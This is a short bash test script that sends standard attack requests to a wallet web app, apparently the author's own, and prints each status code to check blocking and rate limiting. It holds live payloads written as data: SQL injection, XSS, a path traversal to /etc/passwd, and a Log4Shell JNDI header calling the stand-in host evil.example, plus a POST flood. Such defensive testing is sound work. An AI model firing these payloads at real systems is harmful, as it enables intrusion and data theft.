#!/bin/bash
# Sends some known attack requests and prints the status code of each.
# 200 = reached the app, 403 = blocked, 429 = rate limited, 000 = no answer
# -k is needed when testing the load balancer address directly (its certificate is for Cloudflare)
# Usage: bash tests/attacks.sh https://wallet.sayed12.dpdns.org
URL=${1:-https://wallet.sayed12.dpdns.org}

try() {
  LABEL=$1; shift
  CODE=$(curl -sk -o /dev/null -w "%{http_code}" --max-time 10 "$@")
  printf "%-28s %s\n" "$LABEL" "$CODE"
}

echo "Target: $URL"
try "Normal visitor"         "$URL/"
try "SQL injection (union)"  "$URL/api/transactions?q=1%27%20UNION%20SELECT%20password%20FROM%20wallets"
try "SQL injection (or 1=1)" "$URL/api/transactions?q=%27%20or%201=1--"
try "XSS"                    "$URL/api/transactions?q=%3Cscript%3Ealert(1)%3C/script%3E"
try "Path traversal"         "$URL/api/transactions?q=../../etc/passwd"
try "Log4Shell header"       -H 'X-Api-Version: ${jndi:ldap://evil.example/a}' "$URL/"
try "Scanner (sqlmap)"       -A "sqlmap/1.8" "$URL/"
try "AI crawler (GPTBot)"    -A "Mozilla/5.0 (compatible; GPTBot/1.2)" "$URL/"
try "AI crawler (ClaudeBot)" -A "Mozilla/5.0 (compatible; ClaudeBot/1.0)" "$URL/"

echo
echo "Transfer flood (15 fast POSTs to /api/transfer):"
for i in $(seq 1 15); do
  printf '%s ' "$(curl -sk -o /dev/null -w '%{http_code}' --max-time 10 -X POST "$URL/api/transfer" \
    -H 'Content-Type: application/json' -d '{"from_id":1,"to_id":2,"amount":1}')"
done
echo
